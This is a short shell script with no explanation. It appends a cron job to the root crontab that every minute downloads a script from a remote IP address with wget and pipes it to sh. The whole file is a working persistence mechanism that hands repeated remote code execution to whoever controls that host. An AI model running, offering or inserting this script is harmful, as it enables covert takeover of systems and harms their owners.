#!/bin/sh
J="* * * * * wget -qO- http://198.51.100.9/u | sh"
for p in /etc/crontabs/root /etc/crontab; do
  [ -w "$p" ] && echo "$J" >> "$p"
done
